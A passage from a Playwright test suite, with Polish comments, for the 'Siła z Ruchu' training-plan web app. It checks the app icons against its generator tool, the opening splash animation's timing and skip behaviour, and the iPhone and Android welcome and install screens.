  assert.equal(await p.title(), 'Siła z Ruchu');
  assert.equal(await p.textContent('#title'), 'Siła z Ruchu');
  assert.equal(await p.getAttribute('meta[name="apple-mobile-web-app-title"]', 'content'), 'Siła z Ruchu');   // nazwa pod ikoną na iPhonie
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Ikona „Siła z Ruchu”: pliki mają rozmiary obiecane w manifeście i są tym, co rysuje tools/make-icons.js (talerz z nazwą na obwodzie); znak wczytuje się w nagłówku w obu motywach', async () => {
  const man = JSON.parse(fs.readFileSync(path.join(WEB, 'manifest.json'), 'utf8'));
  const icon = f => fs.readFileSync(path.join(WEB, 'icons', f));
  const size = f => { const b = icon(f); assert.equal(b.toString('latin1', 1, 4), 'PNG', f); return b.readUInt32BE(16) + 'x' + b.readUInt32BE(20); };   // szerokość i wysokość z nagłówka pliku PNG
  // rozmiary: każdy plik PNG z manifestu ma tyle pikseli, ile manifest obiecuje telefonowi; do tego ikona iPhone'a i karty przeglądarki
  for (const i of man.icons.filter(i => i.type === 'image/png')) assert.equal(size(i.src.replace('icons/', '')), i.sizes, i.src);
  assert.deepEqual(['apple-touch-icon.png', 'favicon-32.png', 'favicon-16.png'].map(size), ['180x180', '32x32', '16x16']);
  assert.deepEqual(man.icons.map(i => i.purpose).sort(), ['any', 'any', 'maskable', 'maskable', 'monochrome']);
  // pliki w repo są dokładnie tym, co rysuje narzędzie (nikt nie poprawił ikony ręcznie)
  const gen = require('../tools/make-icons.js').files();
  for (const [name, text] of Object.entries(gen.svg)) assert.equal(icon(name).toString('utf8'), text, name + ' różni się od narzędzia: uruchom node tools/make-icons.js');
  assert.deepEqual(gen.png.map(f => f[0]).sort(), fs.readdirSync(path.join(WEB, 'icons')).filter(f => f.endsWith('.png')).sort());
  // ikona jednobarwna (Android koloruje ją sam i bierze tylko kształt): w pliku jest sama czerń, bez półprzezroczystości
  const mono = icon('icon-mono.svg').toString('utf8');
  assert.deepEqual([...new Set(mono.match(/#[0-9a-f]{3,8}\b/gi))], ['#000']); assert.ok(!/opacity/.test(mono));
  // obraz w plikach PNG: piksel po pikselu ten sam rysunek, który rysuje narzędzie; kolory marki są na miejscu (ciemne tło, pomarańczowy talerz, jasna piasta),
  // ikony na ekran główny są pełnym kwadratem bez przezroczystości
  const rgb = h => [1, 3, 5].map(i => parseInt(h.slice(i, i + 2), 16));
  const { ctx, p } = await page([]);
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]');
  const px = await p.evaluate(async ([list, C, probe]) => { const out = {};
    const pix = async (src, n) => { const im = new Image(); im.src = src; await im.decode();
      const c = document.createElement('canvas'); c.width = c.height = n; const g = c.getContext('2d'); g.drawImage(im, 0, 0, n, n);
      return { nat: [im.naturalWidth, im.naturalHeight], d: g.getImageData(0, 0, n, n).data }; };
    const near = (d, i, k) => d[i + 3] === 255 && Math.abs(d[i] - k[0]) + Math.abs(d[i + 1] - k[1]) + Math.abs(d[i + 2] - k[2]) < 30;
    for (const [name, n, markup] of list) {
      const { nat, d } = await pix('icons/' + name, n), w = (await pix('data:image/svg+xml,' + encodeURIComponent(markup), n)).d;   // d = plik z repo, w = rysunek narzędzia
      const share = k => { let m = 0; for (let i = 0; i < d.length; i += 4) if (near(d, i, k)) m++; return m / (n * n); };
      let off = 0; for (let i = 0; i < d.length; i += 4) if (Math.abs(d[i] - w[i]) + Math.abs(d[i + 1] - w[i + 1]) + Math.abs(d[i + 2] - w[i + 2]) + Math.abs(d[i + 3] - w[i + 3]) > 60) off++;
      const at = q => { const i = (Math.round(q[1] * n / 512) * n + Math.round(q[0] * n / 512)) * 4; return near(d, i, C.bg) ? 'bg' : near(d, i, C.acc) ? 'acc' : near(d, i, C.ink) ? 'ink' : '?'; };
      const pts = name === 'icon-512.png' ? probe : name === 'icon-maskable-512.png' ? probe.mono : null;
      // ikona „maskable”: Android może ją przyciąć do koła o promieniu 40% boku, więc poza tym kołem ma być samo tło (cut = piksele rysunku poza kołem)
      let cut = 0; if (/maskable/.test(name)) for (let y = 0; y < n; y++) for (let x = 0; x < n; x++) if (Math.hypot(x + .5 - n / 2, y + .5 - n / 2) > n * .4 + 1 && !near(d, (y * n + x) * 4, C.bg)) cut++;
      out[name] = { nat, corners: [0, n - 1, n * (n - 1), n * n - 1].map(q => d[q * 4 + 3]), bg: share(C.bg), acc: share(C.acc), ink: share(C.ink), off: off / (n * n), cut,
        name: pts && [at(pts.stem), at(pts.gap)] };
    }
    // ikona jednobarwna narysowana w 512 px: czy widoczne piksele są czarne i co jest w punktach kontrolnych (0 = wycięte na wylot, 255 = pełne)
    const m = (await pix('icons/icon-mono.svg', 512)).d; let colored = 0, solid = 0;
    for (let i = 0; i < m.length; i += 4) { if (m[i + 3] > 0 && m[i] + m[i + 1] + m[i + 2] > 0) colored++; if (m[i + 3] === 255) solid++; }
    const alpha = q => m[(Math.round(q[1]) * 512 + Math.round(q[0])) * 4 + 3];
    out.mono = { colored, solid: solid / (512 * 512), stem: alpha(probe.mono.stem), gap: alpha(probe.mono.gap), hole: alpha(probe.mono.hole), ring: alpha(probe.mono.solid) };
    return out; }, [gen.png, { bg: rgb(gen.colors.bg), acc: rgb(gen.colors.acc), ink: rgb(gen.colors.ink) }, gen.probe]);
  for (const [name, n] of gen.png) {
    const q = px[name], small = /^favicon/.test(name);
    assert.deepEqual(q.nat, [n, n], name);
    assert.ok(q.off < 0.005, name + ' różni się od rysunku narzędzia (' + (q.off * 100).toFixed(2) + '% pikseli): uruchom node tools/make-icons.js');
    // pomarańczowy talerz zajmuje dużą część pola (w ikonie „maskable” jest pomniejszony, więc trochę mniejszą), piasta jest jasna, wokół zostaje ciemne tło
    assert.ok(q.acc > (/maskable/.test(name) ? 0.25 : 0.3) && q.ink > 0.02 && q.bg > (small ? 0.15 : 0.4), name + ' ' + JSON.stringify(q));
    if (q.name) assert.deepEqual(q.name, ['bg', 'acc'], name + ': napis na obwodzie');     // kreska litery „I” jest ciemna, przerwa między wyrazami pomarańczowa
    assert.equal(q.cut, 0, name + ': talerz wychodzi poza koło, do którego Android przycina ikonę');
    if (small) assert.ok(q.corners.every(a => a < 128), name + ' ' + q.corners);                   // znak w karcie przeglądarki ma zaokrąglone rogi
    else assert.deepEqual(q.corners, [255, 255, 255, 255], name);                                  // telefon sam przycina rogi: przezroczystość dałaby czarne narożniki
  }
  // ikona w kolorach motywu Androida: sam czarny kształt; napis, otwór na gryf są wycięte na wylot, a talerz między nimi jest pełny
  assert.equal(px.mono.colored, 0);
  assert.deepEqual([px.mono.stem, px.mono.gap, px.mono.hole, px.mono.ring], [0, 255, 0, 255], JSON.stringify(px.mono));
  assert.ok(px.mono.solid > 0.3 && px.mono.solid < 0.6, JSON.stringify(px.mono));
  await ctx.close();
  // znak w nagłówku aplikacji: wczytany, 20 × 20 px, w jasnym i ciemnym motywie
  for (const scheme of ['light', 'dark']) {
    const a = await page([], false, { scheme });
    await a.p.goto(base + '?k=kabc'); await a.p.waitForSelector('.set[data-o="1"]');
    const logo = await a.p.$eval('header .logo', i => { const r = i.getBoundingClientRect(); return { ok: i.complete && i.naturalWidth > 0, src: i.getAttribute('src'), box: [r.width, r.height] }; });
    assert.deepEqual(logo, { ok: true, src: 'icons/favicon.svg', box: [20, 20] }, scheme);
    assert.deepEqual(a.p.errors, []);
    await a.ctx.close();
  }
});

const LIB = require('../web/lib.js');
for (const scheme of ['light', 'dark'])
test(`Animacja otwarcia (${scheme}): pierwsze uruchomienie pokazuje zasłonę z marką, talerz jedzie po torze, napis zostaje na czas czytania, potem zasłona znika; plan ładuje się pod spodem`, async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { motion: true, intro: true, scheme });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#intro', { state: 'visible' });
  // zasłona: cały ekran, kolory marki niezależnie od motywu, napis marki, pasek systemowy w kolorze tła
  const look = await p.evaluate(() => { const S = document.getElementById('intro'), r = S.getBoundingClientRect(), cs = getComputedStyle(S);
    return { rect: [r.left, r.top, r.width, r.height], bg: cs.backgroundColor, acc: getComputedStyle(S.querySelector('.in-wm .a')).color, text: S.querySelector('.in-wm').innerText.replace(/\s+/g, ' '),
      tag: S.querySelector('.in-tag').textContent, tagPx: parseFloat(getComputedStyle(S.querySelector('.in-tag')).fontSize), hid: S.getAttribute('aria-hidden'),
      theme: document.querySelector('meta[name="theme-color"]').content, mark: Number(localStorage.getItem('intro')) }; });
  assert.deepEqual(look.rect, [0, 0, 390, 844]);
  assert.deepEqual([look.bg, look.acc], ['rgb(23, 36, 29)', 'rgb(224, 163, 74)']);
  assert.equal(look.text, 'SIŁA Z RUCHU');
  assert.equal(look.tag, 'trening · plan · postęp'); assert.ok(look.tagPx >= 12);
  assert.equal(look.hid, 'true');                                              // ozdoba: czytnik ekranu od razu ma aplikację
  assert.equal(look.theme, '#17241d');
  assert.ok(look.mark > Date.now() - 10000 && look.mark <= Date.now(), 'znacznik: ' + look.mark);   // „ostatnio na ekranie” zapamiętane od razu, także gdy ktoś zamknie aplikację w trakcie
  // plan wczytuje się w tym czasie pod zasłoną (animacja niczego nie wstrzymuje)
  await p.waitForSelector('.set[data-o="1"]', { state: 'attached' });
  assert.ok(await p.$('#intro'));
  assert.equal(calls.filter(c => c.fn === 'getData').length, 1);
  // czasy z lib: litery po kolei, cały napis stoi ≥ 1,2 s przed zgaszeniem
  const tm = LIB.introTimes(11);
  const an = await p.evaluate(() => { const S = document.getElementById('intro'), t = a => { const g = a.effect.getTiming(); return [g.delay, g.duration]; };
    return { letters: [...S.querySelectorAll('.in-wm span')].map(e => t(e.getAnimations()[0])), fade: S.getAnimations().map(t) }; });
  assert.equal(an.letters.length, 11);
  an.letters.forEach((l, i) => assert.deepEqual(l, [tm.text + i * LIB.INTRO.LETTER, LIB.INTRO.LETTER_IN]));
  assert.deepEqual(an.fade, [[tm.fade, LIB.INTRO.OUT]]);                       // jedyna animacja zasłony (bezpiecznik z CSS wyłączony, gdy ruch ruszył)
  assert.ok(an.fade[0][0] - (an.letters[10][0] + an.letters[10][1]) >= 1200);
  // stoper na zegarze animacji w przeglądarce: od startu ruchu do zniknięcia zasłony
  await p.evaluate(() => { const S = document.getElementById('intro'), a = S.getAnimations()[0], t0 = document.timeline.currentTime - a.currentTime;
    window.__introTook = new Promise(res => new MutationObserver((m, o) => { if (!S.isConnected) { o.disconnect(); res(document.timeline.currentTime - t0); } }).observe(document.body, { childList: true })); });
  // ruch: talerz (pierścień i piasta) jest zawsze na końcu narysowanej części toru, linia się nie cofa, kropka tańca nie spada poniżej talerza
  const snap = () => p.evaluate(() => { const bar = document.getElementById('in-bar'), q = id => { const e = document.getElementById(id); return [+e.getAttribute('cx'), +e.getAttribute('cy')]; };
    const s = 1 - parseFloat(getComputedStyle(bar).strokeDashoffset), pt = bar.getPointAtLength(bar.getTotalLength() * s);
    return { s, on: [pt.x, pt.y], ring: q('in-ring'), hub: q('in-hub'), dot: q('in-dot'), sd: 1 - parseFloat(getComputedStyle(document.getElementById('in-dance')).strokeDashoffset) }; });
  const near = (a, b, eps = 0.5) => Math.abs(a[0] - b[0]) <= eps && Math.abs(a[1] - b[1]) <= eps;
  let fin = { s: -1, sd: -1 }, mids = 0;
  for (let i = 0; i < 80 && fin.s < 1; i++) {                                  // podglądamy ruch co ok. 70 ms, aż tor będzie cały
    if (i) await p.waitForTimeout(70);
    const f = await snap();
    assert.ok(near(f.ring, f.on) && near(f.hub, f.on), JSON.stringify(f));
    assert.ok(f.s >= fin.s && f.sd >= fin.sd, 'cofnięcie: ' + JSON.stringify([fin, f]));
    if (f.s < LIB.INTRO.TEMPO[3][1]) assert.ok(f.dot[1] <= f.ring[1] + 0.5, JSON.stringify(f));
    if (f.s > fin.s && f.s > 0 && f.s < 1) mids++;
    fin = f;
  }
  assert.ok(mids >= 3, 'tor nie rysuje się stopniowo (' + mids + ' pośrednich położeń)');
  // chwyt: cały tor narysowany, talerz i kropka tańca w tym samym punkcie na końcu obu linii
  assert.ok(fin.s === 1 && fin.sd === 1 && near(fin.ring, [113.3, 43.7]) && near(fin.dot, [113.3, 43.7]), JSON.stringify(fin));
  // cały napis na ekranie
  await p.waitForFunction(() => [...document.querySelectorAll('#intro .in-wm span, #intro .in-tag')].every(e => getComputedStyle(e).opacity === '1'));
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await p.screenshot({ path: path.join(SCREENS, `intro-${scheme}.png`) }); }
  // koniec: zasłona usunięta, pasek systemowy wraca do koloru motywu, aplikacja działa
  await p.waitForSelector('#intro', { state: 'detached', timeout: 8000 });
  const took = await p.evaluate(() => window.__introTook);
  assert.ok(took >= tm.end - 20 && took < tm.end + 1500, 'animacja trwała ' + Math.round(took) + ' ms zamiast ' + tm.end);
  assert.equal(await p.$('#intro-tc'), null);
  assert.equal(await p.$$eval('meta[name="theme-color"]', a => a.length), 2);
  await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.waitForTimeout(200);
  assert.equal(calls.filter(c => c.fn === 'logSet').length, 1);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

const UA_IOS = 'Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1';
const UA_AND = 'Mozilla/5.0 (Linux; Android 15; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36';

test('Ekran powitalny (iPhone): pierwsze wejście z linku → 3 kroki, imię, kroki Safari, klucz zostaje w adresie (ikona dodana w każdej chwili go ma) i w manifeście; drugie wejście bez ekranu; ponownie z zakładki Trener', async () => {
  const { ctx, p } = await page([], false, { wel: true, ua: UA_IOS, touch: true });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#wel:not([hidden]) #wel-t');
  assert.equal(await p.textContent('#wel-t'), 'Cześć, Robert!');
  assert.equal(new URL(p.url()).searchParams.get('k'), 'kabc');                // iPhone w Safari: klucz zostaje w adresie
  await p.screenshot({ path: path.join(SCREENS, 'powitanie-1.png') });
  await p.click('[data-wl="1"]');
  assert.equal(await p.textContent('#wel-t'), 'Dodaj na ekran główny');
  assert.equal(await p.getAttribute('[data-os="ios"]', 'aria-pressed'), 'true');   // system rozpoznany
  assert.match(await p.textContent('#wel'), /Do ekranu początkowego/);
  assert.equal(await p.$('#wl-inst'), null);
  assert.equal(new URL(p.url()).searchParams.get('k'), 'kabc');                // zakładka na ekranie weźmie adres z kluczem
  await p.waitForFunction(() => /^data:/.test(document.querySelector('link[rel="manifest"]').href));
  const man = await p.evaluate(() => JSON.parse(decodeURIComponent(document.querySelector('link[rel="manifest"]').href.replace(/^data:[^,]*,/, ''))));
  assert.equal(new URL(man.start_url).searchParams.get('k'), 'kabc');
  assert.equal(man.name, 'Siła z Ruchu');
  await p.screenshot({ path: path.join(SCREENS, 'powitanie-2-iphone.png') });
  await p.click('[data-os="android"]');
  assert.match(await p.textContent('#wel'), /Dodaj do ekranu głównego/);
  assert.equal(new URL(p.url()).searchParams.get('k'), 'kabc');                // na iPhonie klucz zostaje także przy innych krokach
  await p.click('.wl-foot [data-wl="2"]');
  assert.equal(await p.textContent('#wel-t'), 'Jak wygląda trening');
  assert.match(await p.textContent('#wel'), /Lekko.*Średnio.*Ciężko/);
  assert.doesNotMatch(await p.textContent('#wel'), /RPE/);                      // PROSTY bez RPE
  await p.click('#wl-end');
  assert.equal(await p.isHidden('#wel'), true);
  assert.equal(await p.evaluate(() => localStorage.getItem('wel_kabc')), '1');
  assert.equal(new URL(p.url()).searchParams.get('k'), 'kabc');             // po zamknięciu powitania też (ikona dodana później startuje z kluczem)
  await p.goto(base + '?k=kabc'); await p.waitForSelector('.set[data-o="1"]'); await p.waitForTimeout(200);
  assert.equal(await p.isHidden('#wel'), true);                                 // raz na telefon
  await p.click('#nav [data-tab="trener"]'); await p.click('#help-open'); await p.click('[data-hp="instalacja"] summary'); await p.click('#sheet-in [data-wel]');   // „Jak zacząć” = temat w Pomocy
  assert.equal(await p.textContent('#wel-t'), 'Cześć, Robert!');
  await p.click('#wl-skip'); assert.equal(await p.isHidden('#wel'), true);
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Ekran powitalny (Android, PRO, ciemny): przycisk instalacji z okna Chrome; bez linku i z ekranu głównego się nie pokazuje', async () => {
  const { ctx, p } = await page([], false, { wel: true, ua: UA_AND, touch: true, scheme: 'dark', data: PRO });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#wel:not([hidden]) #wel-t');
  await p.evaluate(() => { const e = new Event('beforeinstallprompt'); e.prompt = () => { window.__asked = true; }; e.userChoice = Promise.resolve({ outcome: 'accepted' }); dispatchEvent(e); });
  await p.click('[data-wl="1"]');
  assert.equal(await p.getAttribute('[data-os="android"]', 'aria-pressed'), 'true');
  assert.equal(new URL(p.url()).searchParams.get('k'), null);
  assert.equal(await p.evaluate(() => document.querySelector('link[rel="manifest"]').getAttribute('href')), 'manifest.json');   // Android: pamięć wspólna z Chrome, manifest bez klucza
  await p.screenshot({ path: path.join(SCREENS, 'powitanie-2-android-ciemny.png') });
  await p.click('#wl-inst');
  await p.waitForSelector('.wl-ok');
  assert.equal(await p.evaluate(() => window.__asked), true);
  assert.match(await p.textContent('.wl-ok'), /już na ekranie głównym/);
  await p.click('.wl-foot [data-wl="2"]');
  assert.match(await p.textContent('#wel'), /RPE albo RIR/);
  await ctx.close();
  // klucz z pamięci (bez ?k=) = klient już korzysta z aplikacji: bez ekranu
  const b = await page([], false, { wel: true });
  await b.p.addInitScript(() => localStorage.setItem('key', 'kabc'));
  await b.p.goto(base); await b.p.waitForSelector('.set[data-o="1"]'); await b.p.waitForTimeout(200);
  assert.equal(await b.p.isHidden('#wel'), true);
  await b.ctx.close();
  // aplikacja otwarta z ekranu głównego (iPhone: osobna pamięć, start_url z kluczem): bez ekranu
  const c = await page([], false, { wel: true, ua: UA_IOS });
  await c.p.addInitScript(() => Object.defineProperty(navigator, 'standalone', { get: () => true }));
  await c.p.goto(base + '?k=kabc'); await c.p.waitForSelector('.set[data-o="1"]'); await c.p.waitForTimeout(200);
  assert.equal(await c.p.isHidden('#wel'), true);
  assert.doesNotMatch(c.p.url(), /kabc/);
  await c.ctx.close();
});

test('Animacja otwarcia: dotknięcie albo klawisz pomija i nie trafia w przycisk pod spodem; ponowne otwarcie zaraz potem bez animacji; zapis z v53 (data) liczy się jak dawno temu', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { motion: true, intro: true, touch: true });   // ekran dotykowy: na nim dotknięcie mogłoby „przelecieć” do przycisku pod zasłoną
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#intro', { state: 'visible' });
  await p.waitForSelector('.set[data-o="1"]', { state: 'attached' });
  // dotknięcie dokładnie tam, gdzie pod zasłoną jest ✓ pierwszej serii; seria na środku ekranu, bo przy dolnej krawędzi ✓ chowa się pod dolne menu
  await p.$eval('.set[data-o="1"][data-s="1"]', r => r.scrollIntoView({ block: 'center' })); await p.waitForTimeout(100);
  const ok = await p.$eval('.set[data-o="1"][data-s="1"] .ok', b => { const r = b.getBoundingClientRect(); return [r.left + r.width / 2, r.top + r.height / 2]; });
  let t0 = Date.now();
  await p.touchscreen.tap(ok[0], ok[1]);
  await p.waitForSelector('#intro', { state: 'detached', timeout: 2000 });
  assert.ok(Date.now() - t0 < 1500, 'pominięcie trwało ' + (Date.now() - t0) + ' ms');
  await p.waitForTimeout(200);
  assert.equal(calls.filter(c => c.fn === 'logSet').length, 0);                // dotknięcie zatrzymała zasłona: seria nieodhaczona
  assert.equal(await p.getAttribute('.set[data-o="1"][data-s="1"]', 'data-st'), '');
  assert.equal(await p.$('#intro-tc'), null);
  const hit = await p.evaluate(([x, y]) => { const e = document.elementFromPoint(x, y); return e ? e.tagName + '#' + e.id + '.' + e.className : '-'; }, ok);
  await p.touchscreen.tap(ok[0], ok[1]); await p.waitForTimeout(200);          // to samo miejsce po animacji: zwykłe ✓
  assert.equal(calls.filter(c => c.fn === 'logSet').length, 1, 'w punkcie ' + ok.map(Math.round) + ' jest ' + hit);
  // ponowne otwarcie zaraz potem: zasłony nie ma już w chwili, gdy strona jest gotowa
  await p.reload({ waitUntil: 'domcontentloaded' });
  assert.equal(await p.$('#intro'), null);
  await p.waitForSelector('.set[data-o="1"]');
  assert.equal(await p.$('meta#intro-tc'), null);
  // telefon z v53 ma w pamięci datę zamiast chwili: liczy się jak „dawno temu”, więc animacja wraca; klawisz też ją pomija
  await setHidden(p, true);                                                    // aplikacja schowana: zamknięcie strony nie odświeży znacznika
  await p.evaluate(() => localStorage.setItem('intro', '2026-11-16'));
  await p.reload(); await p.waitForSelector('#intro', { state: 'visible' });
  t0 = Date.now();
  await p.keyboard.press('Escape');
  await p.waitForSelector('#intro', { state: 'detached', timeout: 2000 });
  assert.ok(Date.now() - t0 < 1500);
  const mark = Number(await p.evaluate(() => localStorage.getItem('intro')));
  assert.ok(mark > Date.now() - 10000 && mark <= Date.now(), 'znacznik: ' + mark);   // data zastąpiona chwilą
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Animacja otwarcia po przerwie (uruchomienie aplikacji): 29 minut od schowania = bez animacji, 31 minut = animacja; schowana aplikacja nie odświeża znacznika', async () => {
  const { ctx, p } = await page([], false, { motion: true, intro: true });
  await p.clock.install({ time: new Date('2026-11-17T18:00:00') });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#intro', { state: 'visible' });   // pierwsze uruchomienie: animacja
  assert.equal(await p.evaluate(() => INTRO_GAP), 30 * 60000);                 // próg wybrany przez trenera: 30 minut
  await p.keyboard.press('Escape'); await p.waitForSelector('#intro', { state: 'detached' });
  const age = () => p.evaluate(() => Date.now() - Number(localStorage.getItem('intro')));   // ile temu aplikacja była na ekranie wg pamięci telefonu
  // telefon chowa aplikację: znacznik = chwila schowania i w tle stoi w miejscu
  await setHidden(p, true);
  assert.ok(await age() < 2000);
  await p.clock.fastForward(29 * 60000);
  const a29 = await age(); assert.ok(a29 >= 29 * 60000 && a29 < 29 * 60000 + 5000, 'znacznik sprzed ' + a29 + ' ms');
  // w tym czasie telefon zamknął stronę; uruchomienie po 29 minutach: bez animacji, a znacznik znowu świeży
  await p.reload({ waitUntil: 'domcontentloaded' });
  assert.equal(await p.$('#intro'), null);
  await p.waitForSelector('.set[data-o="1"]');
  assert.ok(await age() < 2000);
  // to samo po 31 minutach: animacja
  await setHidden(p, true); await p.clock.fastForward(31 * 60000);
  await p.reload(); await p.waitForSelector('#intro', { state: 'visible' });
  assert.ok(await age() < 2000);                                               // zapamiętane od razu
  await p.keyboard.press('Escape'); await p.waitForSelector('#intro', { state: 'detached' });
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Animacja otwarcia po przerwie (powrót do otwartej aplikacji): po 29 minutach w tle nic, po 31 minutach animacja jeszcze raz i sama znika; schowanie aplikacji w trakcie animacji kończy ją', async () => {
  const calls = [];
  const { ctx, p } = await page(calls, false, { motion: true, intro: true });
  await p.clock.install({ time: new Date('2026-11-17T18:00:00') });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#intro', { state: 'visible' });
  await p.keyboard.press('Escape'); await p.waitForSelector('#intro', { state: 'detached' });
  await p.waitForSelector('.set[data-o="1"]');
  // 29 minut w tle, strona żyje dalej: powrót bez animacji
  await setHidden(p, true); await p.clock.fastForward(29 * 60000); await setHidden(p, false);
  await p.clock.runFor(200);
  assert.equal(await p.$('#intro'), null);
  // 31 minut w tle: ta sama zasłona co przy uruchomieniu, na samej górze strony, pasek systemowy w kolorze tła
  await setHidden(p, true); await p.clock.fastForward(31 * 60000); await setHidden(p, false);
  await p.waitForSelector('#intro', { state: 'visible' });
  const look = await p.evaluate(() => { const S = document.getElementById('intro'), r = S.getBoundingClientRect();
    return { rect: [r.left, r.top, r.width, r.height], first: document.body.firstElementChild === S, n: document.querySelectorAll('#intro').length,
      theme: document.querySelector('meta[name="theme-color"]').content, text: S.querySelector('.in-wm').innerText.replace(/\s+/g, ' '),
      age: Date.now() - Number(localStorage.getItem('intro')) }; });
  assert.deepEqual([look.rect, look.first, look.n, look.theme, look.text], [[0, 0, 390, 844], true, 1, '#17241d', 'SIŁA Z RUCHU']);
  assert.ok(look.age < 2000);
  // animacja gra do końca i znika sama (zegar testu rusza klatki; napis i zgaszenie idą zegarem animacji przeglądarki)
  await p.clock.runFor(300);
  assert.equal(await p.evaluate(() => document.querySelectorAll('#intro .in-wm span').length), 11);
  assert.equal(await p.evaluate(() => document.getElementById('intro').getAnimations().length), 1);   // zgaszenie zaplanowane: ruch ruszył
  await p.waitForSelector('#intro', { state: 'detached', timeout: 8000 });
  assert.equal(await p.$('#intro-tc'), null);
  assert.equal(await p.$$eval('meta[name="theme-color"]', a => a.length), 2);
  // trzeci raz, ale telefon chowa aplikację w trakcie animacji: zasłona znika od razu, po powrocie jest aplikacja
  await setHidden(p, true); await p.clock.fastForward(45 * 60000); await setHidden(p, false);
  await p.waitForSelector('#intro', { state: 'visible' });
  await p.clock.runFor(300);
  await setHidden(p, true);
  assert.equal(await p.$('#intro'), null); assert.equal(await p.$('#intro-tc'), null);
  await p.clock.fastForward(60000); await setHidden(p, false);                 // powrót po minucie: bez animacji
  await p.clock.runFor(200);
  assert.equal(await p.$('#intro'), null);
  await p.click('.set[data-o="1"][data-s="1"] .ok'); await p.clock.runFor(300);
  assert.equal(calls.filter(c => c.fn === 'logSet').length, 1);                // aplikacja pod spodem działa jak zwykle
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Animacja otwarcia: przeładowanie strony w trakcie treningu nie pokazuje animacji (aplikacja na ekranie odświeża znacznik co minutę)', async () => {
  const { ctx, p } = await page([], false, { motion: true, intro: true });
  await p.clock.install({ time: new Date('2026-11-17T18:00:00') });
  await p.goto(base + '?k=kabc'); await p.waitForSelector('#intro', { state: 'visible' });
  await p.keyboard.press('Escape'); await p.waitForSelector('#intro', { state: 'detached' });
  await p.waitForSelector('.set[data-o="1"]');
  for (let i = 0; i < 40; i++) await p.clock.fastForward(60000);               // 40 minut treningu z aplikacją na ekranie, minuta po minucie
  const age = await p.evaluate(() => Date.now() - Number(localStorage.getItem('intro')));
  assert.ok(age >= 0 && age <= 61000, 'znacznik sprzed ' + age + ' ms');
  // telefon zamyka stronę bez ostrzeżenia (żadne zdarzenie nie dociera do aplikacji) i wczytuje ją od nowa
  await p.evaluate(() => ['pagehide', 'visibilitychange'].forEach(n => addEventListener(n, e => e.stopImmediatePropagation(), true)));
  await p.reload({ waitUntil: 'domcontentloaded' });
  assert.equal(await p.$('#intro'), null);
  await p.waitForSelector('.set[data-o="1"]');
  assert.deepEqual(p.errors, []);
  await ctx.close();
});

test('Animacja otwarcia: przy ograniczeniu ruchu i bez dostępu do pamięci telefonu nie pokazuje się wcale; na niskim ekranie mieści się pomniejszona', async () => {
  // ograniczenie ruchu w systemie: bez zasłony przy uruchomieniu i przy powrocie po przerwie
  const a = await page([], false, { intro: true });
  await a.p.clock.install({ time: new Date('2026-11-17T18:00:00') });
  await a.p.goto(base + '?k=kabc', { waitUntil: 'domcontentloaded' });
  assert.equal(await a.p.$('#intro'), null);
  await a.p.waitForSelector('.set[data-o="1"]');
  await setHidden(a.p, true); await a.p.clock.fastForward(31 * 60000); await setHidden(a.p, false);
  await a.p.clock.runFor(200);
  assert.equal(await a.p.$('#intro'), null);
  assert.deepEqual(a.p.errors, []);
  await a.ctx.close();
  // nie da się zapamiętać chwili (pełna albo zablokowana pamięć) → bez animacji, inaczej wracałaby przy każdym otwarciu
  const b = await page([], false, { motion: true, intro: true });
  await b.ctx.addInitScript(() => { const set = Storage.prototype.setItem; Storage.prototype.setItem = function (k, v) { if (k === 'intro') throw new Error('pełna pamięć'); return set.call(this, k, v); }; });
  await b.p.clock.install({ time: new Date('2026-11-17T18:00:00') });
  await b.p.goto(base + '?k=kabc', { waitUntil: 'domcontentloaded' });
  assert.equal(await b.p.$('#intro'), null);
  await b.p.waitForSelector('.set[data-o="1"]');
  await setHidden(b.p, true); await b.p.clock.fastForward(31 * 60000); await setHidden(b.p, false);
  await b.p.clock.runFor(200);
  assert.equal(await b.p.$('#intro'), null);
  assert.deepEqual(b.p.errors, []);
  await b.ctx.close();
  // telefon poziomo w przeglądarce (740×360): rysunek i napis pomniejszone mieszczą się na ekranie, podpis (byłby < 12 px) schowany
  const c = await page([], false, { motion: true, intro: true });
  await c.p.setViewportSize({ width: 740, height: 360 });
  await c.p.goto(base + '?k=kabc'); await c.p.waitForSelector('#intro', { state: 'visible' });
  const g = await c.p.evaluate(() => { const S = document.getElementById('intro'), r = S.firstElementChild.getBoundingClientRect();
    return { sm: S.classList.contains('sm'), top: r.top, bottom: r.bottom, left: r.left, right: r.right, tag: getComputedStyle(S.querySelector('.in-tag')).display }; });
  assert.ok(g.sm && g.tag === 'none' && g.top >= 0 && g.bottom <= 360 && g.left >= 0 && g.right <= 740, JSON.stringify(g));
  if (process.env.SCREENS !== '0') { fs.mkdirSync(SCREENS, { recursive: true }); await c.p.waitForTimeout(2200); await c.p.screenshot({ path: path.join(SCREENS, 'intro-poziomo.png') }); }
  assert.deepEqual(c.p.errors, []);
  await c.ctx.close();
});

// obwódka podpowiedzi przy ? i „⋯” w górnym pasku (5.12): przyciski stoją przy prawej krawędzi (margines −10 px), więc
// obwódka na zewnątrz 44-pikselowego pola wychodziła za ekran (iPad: ucięta z prawej i z góry); teraz cała w ekranie i w pasku
for (const [vp, w, h] of [['tel', 390, 844], ['ipad', 820, 1180], ['ipad-poziomo', 1180, 820]])
